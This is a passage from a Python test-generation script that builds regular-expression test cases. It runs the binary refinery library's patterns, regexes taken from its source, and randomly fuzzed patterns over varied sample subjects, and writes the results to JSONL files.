        + b' rot13: ' + codecs.encode('The quick brown fox', 'rot13').encode() + b'\n'
        + b'spaced b64:\n' + b'\n'.join(b64[k:k + 60] for k in range(0, len(b64), 60)) + b'\n'
        + b'spaced hex:\n' + b' '.join(b'%02X' % c for c in blob[:32]) + b'\n' + b'#@~^DgAAAA==\\ko$K6,JCV^GJqAQAAA==^#~@\n'
    )
    wallets = (
        b'BTC 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa 3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy '
        b'bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq ETH 0x52908400098527886E0F7030069857D2E4169EE7 '
        b'XMR 44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A '
        b'LTC LVg2kJoFNg45Nbpy53h7Fe1wKyeXVRhMH9 DOGE D7Y55r6Yoc1G8EECxkQ6SuSjTgGJJ7M6yD XRP rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh '
        b'TRX TJRabPrwbZy45sbavfcjinPJC18kjpRTv8 ADA addr1qx2fxv2umyhttkxyxp8x0dlpdt3k6cwng5pxj3jhsydzer3jcu5d8ps7zex2k2xt3uqxgjqnnj83ws8lhrn648jjxtwq2ytjqp '
        b'DASH XpESxaUmonkq8RaLLp46Brx2K39ggQe226 ZEC t1Rv4exT7bqhZqi2j7xz8bUHDMxwosrjADU '
        b'XLM GBRPYHIL2CI3FNQ4BXLFMNDLFJUNPU2HY3ZMFSHONUCEOASW7QC7OX2H WIF 5HueCGU8rMjxEXxiPuD5BDku4MkFqeZyd4dZ1jvhTVqvbTLvyTJ\n'
    )
    data_json = (
        b'{"name": "test", "list": [1, 2.5, -3e2, true, null], "nested": {"k": "v\\"q", "u": "\\u00e9"}, "e": []}\n'
        b'[{"a":1},{"b":[{"c":{}}]}] not json {a: 1} "lonely string" [1, 2, 3] {"x": [1, {"y": 2}]}\n'
    )
    misc = (
        b'Mon, 02 Jan 2006 15:04:05 GMT; 2006-01-02T15:04:05Z; 01/02/2006; 2-Jan-06; Jan 2 2006; 20060102; 15:04\n'
        b'environment %PATH% %USERPROFILE%\\x $(VAR) %1 %% %a%b% abc_def.ghi-jkl  UPPER lower MiXeD 123abc abc123\n'
        b'sockets: example.com:80 10.1.2.3:65535 host.local:99999 [2001:db8::1]:443 localhost:8080 a.b:1\n'
        b'domains: example.com sub.example.co.uk xn--bcher-kva.example a.b.c.d.e.museum not_a_domain.invalidtld '
        b'file.exe file.dll script.js evil.zip readme.md e.mail@x.io UPPER.COM -bad-.com 1.2.3.4.in-addr.arpa\n'
    )
    utf16 = text[:260].decode('ascii').encode('utf-16le')
    pieces = [text, paths, ips, numbers, powershell, vba, javascript, batch, csource, pem, hexdump, uu, encodings,
              wallets, data_json, misc]
    subjects = list(pieces)
    subjects.append(utf16)
    subjects.append(noise)
    subjects.append(noise[:200] + text[:200] + noise[200:300] + paths[:150] + noise[300:400] + b64 + noise[400:500])
    subjects.append(b'\n'.join(pieces))
    small = [
        b'', b'a', b'\n', b' ', b'0', b'http://example.com', b'http://example.com/', b'1.2.3.4', b'user@example.com',
        b'example.com', b'C:\\a.txt', b'/bin/sh', b'"str"', b"'str'", b'0x41', b'-1.5e3', b'[1,2,3]', b'["a","b"]',
        b'deadbeef', b'DEADBEEF', b'TWFu', b'TWE=', b'T Q==', b'{}', b'[]', b'%41', b'&amp;', b'&#x41;', b'AAAA',
        b'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!',
        b'A' * 300, b'0' * 200, b'ab' * 150, b'a.' * 120, b'a.b.c.d.e.f.g.h.i.j.k.l.m.n.o.p.q.r.s.t.u.v.w.x.y.z.' * 4,
        b'/' * 200, b'\\' * 200, b'a/' * 120, b'a\\' * 120, b'%' * 200, b'"' * 101, b'""' * 50 + b'"', b"'" * 101,
        b'1.' * 100, b'1.1.1.' * 40, b':' * 100, b'a:' * 100, b'::' * 60, b'a@' * 100, b'-' * 200, b'_' * 200,
        b'x' * 2000, b'https://' + b'a' * 300 + b'.com/' + b'b' * 300, b'a' * 64 + b'@' + b'b' * 64 + b'.com',
        b'{"a":' * 30, b'[' * 100, b'[1,' * 60, b'&H' + b'F' * 100, b'"a" & ' * 40, b'Chr(1) & ' * 40,
        b'C:\\' + b'dir\\' * 60 + b'file.txt', b'/usr' + b'/lib' * 80, b'..\\' * 80, b'=' * 100, b'+/' * 100,
        b'ab cd ' * 80, b'0x' * 100, b'0x41, ' * 60, b'1, ' * 100, b'1.5, ' * 80, b'"a", ' * 60,
        b' \t\r\n' * 50, b'\x00' * 100, b'a\x00' * 100, b'\xff' * 100, bytes(range(256)),
    ]
    return subjects, small


def refinery_patterns():
    import enum
    import refinery.lib.patterns as P
    out = []
    seen = set()
    for name in sorted(vars(P)):
        value = getattr(P, name)
        if isinstance(value, type) and issubclass(value, enum.Enum) and value is not P._PatternEnum:
            for member in value:
                pattern = member.value
                label = F'{name}.{member.name}'
                out.append((label, bytes(pattern.bin_pattern), int(pattern.flags)))
                # the form that is compiled for binary data: wrapped in a group
                out.append((label + ' (bin)', B'(%s)' % pattern.bin_pattern, int(pattern.flags)))
                try:
                    pattern.bin
                except re.error as E:
                    print(F'  {label} does not compile: {E}')
                seen.add(bytes(pattern.bin_pattern))
    for name in sorted(vars(P)):
        value = getattr(P, name)
        if isinstance(value, P.pattern):
            if bytes(value.bin_pattern) not in seen:
                seen.add(bytes(value.bin_pattern))
                out.append((name, bytes(value.bin_pattern), int(value.flags)))
        elif isinstance(value, str) and name.startswith('_p') and len(value) > 3:
            try:
                data = value.encode('ascii')
            except UnicodeEncodeError:
                continue
            if data not in seen:
                seen.add(data)
                out.append((name, data, 0))
    try:
        for args in [(1, 0), (4, 16), (0, 20), (8, 0)]:
            for name in ('integer', 'string', 'cmdstr'):
                p = P.pattern_with_size_limits(getattr(P.formats, name).value, *args)
                data = bytes(p.bin_pattern) if hasattr(p, 'bin_pattern') else bytes(p)
                if data not in seen:
                    seen.add(data)
                    out.append((F'{name}{args}', data, 0))
    except Exception as E:
        print('pattern_with_size_limits:', E)
    return out


def write_refinery(oracle):
    writer = Writer(oracle, slow_threshold=1.0)
    subjects, small = corpus()
    patterns = refinery_patterns()
    template = 'sub:' + b'<\\g<0>>'.hex()
    for name, pattern, flags in patterns:
        plan = []
        if name.endswith('(bin)'):
            # the same pattern in a group: the matches are the same, check the long subjects only
            for subject in subjects:
                plan.append((subject, ['it', template], None))
        else:
            for k, subject in enumerate(subjects):
                operations = ['it', 's@n/2', 'm', 'fm', 'it@n/3,2n/3']
                if k < 4:
                    operations += [template, 'sp:5']
                plan.append((subject, operations, None))
            for subject in small:
                plan.append((subject, ['it', 'fm', 'm'], ['it']))
        writer.add('refinery', pattern, flags, plan, name=name)
    writer.write(OUT / 'refinery.jsonl')
    return writer.slow


# --------------------------------------------------------------------------------------------
# (3) regular expression literals in the source code of refinery
# --------------------------------------------------------------------------------------------

RE_FUNCTIONS = {'compile', 'sub', 'subn', 'search', 'match', 'fullmatch', 'split', 'findall', 'finditer'}


def constant_of(node):
    if isinstance(node, ast.Constant) and isinstance(node.value, (str, bytes)):
        return node.value
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        left = constant_of(node.left)
        right = constant_of(node.right)
        if left is not None and right is not None and type(left) is type(right):
            return left + right
    return None


def flags_expr(node):
    if node is None:
        return 0
    if isinstance(node, ast.Attribute) and isinstance(node.value, ast.Name) and node.value.id == 're':
        value = getattr(re, node.attr, None)
        return int(value) if isinstance(value, re.RegexFlag) else None
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.BitOr):
        left = flags_expr(node.left)
        right = flags_expr(node.right)
        if left is None or right is None:
            return None
        return left | right
    return None


def source_patterns():
    found = {}
    for path in sorted((REFINERY / 'refinery').rglob('*.py')):
        try:
            tree = ast.parse(path.read_text(encoding='utf-8'))
        except (SyntaxError, UnicodeDecodeError):
            continue
        for node in ast.walk(tree):
            if not isinstance(node, ast.Call):
                continue
            func = node.func
            if not (isinstance(func, ast.Attribute) and func.attr in RE_FUNCTIONS
                    and isinstance(func.value, ast.Name) and func.value.id == 're'):
                continue
            if not node.args:
                continue
            value = constant_of(node.args[0])
            if value is None:
                continue
            if isinstance(value, str):
                try:
                    value = value.encode('ascii')
                except UnicodeEncodeError:
                    continue
            flags_node = None
            for keyword in node.keywords:
                if keyword.arg == 'flags':
                    flags_node = keyword.value
            if flags_node is None:
                position = {'compile': 1, 'sub': 4, 'subn': 4, 'split': 3}.get(func.attr, 2)
                if len(node.args) > position:
                    flags_node = node.args[position]
            flags = flags_expr(flags_node)
            if flags is None:
                continue
            flags &= ~(re.UNICODE | re.DEBUG)
            if flags & re.LOCALE:
                continue
            where = F'{path.relative_to(REFINERY).as_posix()}:{node.lineno}'
            found.setdefault((value, flags), where)
    return [(where, pattern, flags) for (pattern, flags), where in found.items()]


def write_source(oracle):
    writer = Writer(oracle, slow_threshold=1.0)
    subjects, small = corpus()
    subjects = subjects[:16] + [subjects[18]]
    small = small[:30]
    for where, pattern, flags in source_patterns():
        plan = [(subject, ['it', 'm'], ['it']) for subject in subjects]
        plan += [(subject, ['it', 'fm'], ['it']) for subject in small]
        writer.add('source', pattern, flags, plan, name=where)
    writer.write(OUT / 'source.jsonl')
    return writer.slow


# --------------------------------------------------------------------------------------------
# (4) random patterns
# --------------------------------------------------------------------------------------------

class Generator:
    def __init__(self, rng: random.Random):
        self.rng = rng
        self.groups = 0
        self.names = []

    def atom(self, depth: int) -> str:
        r = self.rng
        k = r.random()
        if k < 0.30:
            return r.choice(['a', 'a', 'b', 'b', 'c', '\\n', '\n', 'A', 'ab', 'ba', 'aa'])
        if k < 0.36:
            return '.'
        if k < 0.44:
            return r.choice(['[ab]', '[^a]', '[a-c]', '[^ab]', '[b\\n]', '[^\\n]', '\\w', '\\W', '\\s', '\\S', '[\\w]',
                             '[^\\w]', '[a]', '[^b]', '[A-b]', '[ac]', '\\d', '\\D', '[\\s\\S]', '[^a-c]'])
        if k < 0.52:
            return r.choice(['^', '$', '\\A', '\\Z', '\\b', '\\B', '^', '$'])
        if k < 0.58 and self.groups:
            return '\\%d' % r.randint(1, min(9, self.groups + (1 if r.random() < 0.1 else 0)))
        if depth <= 0:
            return r.choice(['a', 'b', 'c'])
        if k < 0.70:
            if r.random() < 0.08:
                name = 'n%d' % len(self.names)
                self.names.append(name)
                self.groups += 1
                return '(?P<%s>%s)' % (name, self.alt(depth - 1))
            self.groups += 1
            return '(%s)' % self.alt(depth - 1)
        if k < 0.78:
            return '(?:%s)' % self.alt(depth - 1)
        if k < 0.83:
            return '(?%s%s)' % (r.choice(['=', '!']), self.alt(depth - 1))
        if k < 0.88:
            body = self.alt(depth - 1) if r.random() < 0.4 else r.choice(['a', 'b', '[ab]', 'ab', '\\n', 'a|b', '^', '\\b', '.'])
            return '(?<%s%s)' % (r.choice(['=', '!']), body)
        if k < 0.91:
            return '(?>%s)' % self.alt(depth - 1)
        if k < 0.95:
            group = r.randint(1, max(1, self.groups + 1))
            yes = self.seq(depth - 1)
            if r.random() < 0.6:
                return '(?(%d)%s|%s)' % (group, yes, self.seq(depth - 1))
            return '(?(%d)%s)' % (group, yes)
        if k < 0.98:
            return '(?%s:%s)' % (r.choice(['i', 's', 'm', '-i', '-s', '-m', 'i-s', 'ms', 'x', 'im']), self.alt(depth - 1))
        if self.names and r.random() < 0.5:
            return '(?P=%s)' % r.choice(self.names)
        return r.choice(['', '(?:)', '()'])

    def quantified(self, depth: int) -> str:
        r = self.rng
        atom = self.atom(depth)
        if r.random() < 0.40:
            q = r.choice(['*', '+', '?', '*', '+', '?', '{2}', '{1,2}', '{0,2}', '{2,}', '{,1}', '{0}', '{1}', '{2,3}'])
            k = r.random()
            if k < 0.25:
                q += '?'
            elif k < 0.37:
                q += '+'
            return atom + q
        return atom

    def seq(self, depth: int) -> str:
        r = self.rng
        n = r.choice([0, 1, 1, 1, 2, 2, 2, 3, 3, 4])
        return ''.join(self.quantified(depth) for _ in range(n))

    def alt(self, depth: int) -> str:
        r = self.rng
        n = r.choice([1, 1, 1, 1, 2, 2, 3])
        return '|'.join(self.seq(depth) for _ in range(n))

    def pattern(self) -> tuple[bytes, int]:
        r = self.rng
        self.groups = 0
        self.names = []
        body = self.alt(r.choice([1, 2, 2, 3, 3, 4]))
        flags = 0
        if r.random() < 0.25:
            flags |= r.choice([re.I, re.M, re.S, re.I | re.M, re.M | re.S, re.I | re.S, re.X])
        if r.random() < 0.06:
            body = '(?%s)%s' % (r.choice(['i', 'm', 's', 'x', 'im', 'is', 'a']), body)
        return body.encode('latin1'), flags


def random_subject(rng: random.Random) -> bytes:
    n = rng.choice([0, 1, 2, 3, 3, 4, 4, 5, 5, 6, 6, 7, 8, 9, 10, 12])
    alphabet = b'aaaabbbcc\n' if rng.random() < 0.8 else b'aabbc\nAB a'
    return bytes(rng.choice(alphabet) for _ in range(n))


def random_cases(rng: random.Random):
    n = 8
    cases = ['m', 'fm', 's', 'it', 'sp']
    template = rng.choice([b'<\\g<0>>', b'-', b'[\\1]', b'\\g<1>\\g<1>', b'\\2', b'(\\g<0>)']).hex()
    cases.append('sub:' + template)
    if rng.random() < 0.5:
        pos = rng.randint(0, n)
        end = rng.randint(0, n)
        cases.append('%s@%d,%d' % (rng.choice(['s', 'm', 'fm', 'it']), pos, end))
        cases.append('%s@%d' % (rng.choice(['s', 'it']), pos))
    if rng.random() < 0.3:
        count = rng.randint(1, 3)
        cases.append(rng.choice(['sp:%d' % count, 'sub:%s:%d' % (template, count)]))
    return cases


def write_random(oracle, path: Path, count: int, seed: int):
    rng = random.Random(seed)
    writer = Writer(oracle, slow_threshold=0.05)
    generator = Generator(rng)
    seen = set()
    errors = 0
    made = 0
    while made < count:
        pattern, flags = generator.pattern()
        if (pattern, flags) in seen or len(pattern) < 2:
            continue
        seen.add((pattern, flags))
        subjects = [random_subject(rng) for _ in range(rng.choice([2, 2, 3]))]
        cases = random_cases(rng)
        plan = [(subject, cases, None) for subject in subjects]
        ok = writer.add('random', pattern, flags, plan)
        if ok is None:
            continue
        if not ok:
            if errors >= made // 6 + 20:
                # do not let patterns that fail to compile dominate
                writer.lines.pop()
                writer.count -= 1
                continue
            errors += 1
        made += 1
    writer.write(path)


SYNTAX_ALPHABET = [
    '(', ')', '(', ')', '[', ']', '{', '}', '|', '?', '*', '+', '^', '$', '\\', '.', '-', ',', ':', '<', '>', '=', '!',
    '#', 'P', 'i', 'L', 'm', 's', 'x', 'a', 'u', '0', '1', '2', '7', '8', '9', 'a', 'b', ' ', '\n', 'A', 'Z', 'd', 'w',
    'b', 'B', '(?', '(?:', '(?P<', '(?P=', '(?(', '(?=', '(?<=', '(?<!', '(?!', '(?>', '(?#', '(?i', '(?-', '\\1', '\\x',
    '\\0', '{1', ',2}', '[^', 'n>', 'n)', 'a-', '\\d', '\\b', '&', '~', '\\', "'", '"', '/', '_', 'n',
]

TEMPLATE_ALPHABET = [
    '\\', '\\', '\\g', '\\g<', '<', '>', '0', '1', '2', '3', '7', '8', '9', 'n', 'a', 'x', '\\n', '\\1', '\\g<1>',
    '\\g<n0>', '\\\\', '-', ' ', '\\0', '\\00', '\\x', '_', '+',
]

SYNTAX_SUBJECTS = [b'', b'ab', b'aab1 b\na', b'a{1,2}(?P<n>)[a-b]\\1']


def write_syntax(oracle, path: Path, count: int, seed: int):
    """
    Random strings of syntax elements, and random patterns with a character changed: these
    test that exactly the patterns that Python accepts are accepted.
    """
    rng = random.Random(seed ^ 0x51A7)
    writer = Writer(oracle, slow_threshold=0.05)
    generator = Generator(rng)
    seen = set()
    made = 0
    while made < count:
        if rng.random() < 0.5:
            text = ''.join(rng.choice(SYNTAX_ALPHABET) for _ in range(rng.randint(1, 9)))
        else:
            text = generator.pattern()[0].decode('latin1')
            for _ in range(rng.choice([1, 1, 2])):
                k = rng.randint(0, len(text))
                edit = rng.random()
                if edit < 0.4:
                    text = text[:k] + text[k + 1:]
                elif edit < 0.8:
                    text = text[:k] + rng.choice(SYNTAX_ALPHABET) + text[k:]
                else:
                    text = text[:k] + rng.choice(SYNTAX_ALPHABET) + text[k + 1:]
        pattern = text.encode('latin1')
        flags = rng.choice([0, 0, 0, re.X, re.I, re.M | re.S])
        if not pattern or (pattern, flags) in seen or b'(?L' in pattern or b'L)' in pattern or b'L:' in pattern:
            continue
        seen.add((pattern, flags))
        operations = ['s', 'it']
        for _ in range(2):
            template = ''.join(rng.choice(TEMPLATE_ALPHABET) for _ in range(rng.randint(1, 6)))
            operations.append('sub:' + template.encode('latin1').hex())
        plan = [(subject, operations, ['s']) for subject in SYNTAX_SUBJECTS]
        if writer.add('syntax', pattern, flags, plan) is None:
            continue
        made += 1
    writer.write(path)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument('--fuzz', type=int, default=0, help='only write this many random patterns')
    parser.add_argument('--seed', type=int, default=20261230)
    parser.add_argument('--out', type=Path, default=None)
    parser.add_argument('--only', default='', help='comma-separated: hand,big,refinery,source,random')
    parser.add_argument('--timeout', type=float, default=20.0)
    args = parser.parse_args()
    oracle = Oracle(args.timeout)
    try:
        if args.fuzz:
            out = args.out or (ROOT / 'temp' / 'pyre' / F'fuzz_{args.seed}.jsonl')
            write_random(oracle, out, args.fuzz, args.seed)
            write_syntax(oracle, out.with_name(out.stem + '_syntax.jsonl'), args.fuzz, args.seed)
            return
        only = set(filter(None, args.only.split(',')))
        if not only or 'hand' in only:
            write_hand(oracle)
        if not only or 'random' in only:
            write_random(oracle, OUT / 'random.jsonl', 3000, args.seed)
            write_syntax(oracle, OUT / 'syntax.jsonl', 3000, args.seed)
        if not only or 'refinery' in only:
            write_refinery(oracle)
        if not only or 'source' in only:
            write_source(oracle)
        if not only or 'big' in only:
            oracle.close()
            oracle = Oracle(300.0)
            write_big(oracle)
    finally:
        oracle.close()


if __name__ == '__main__':
    main()
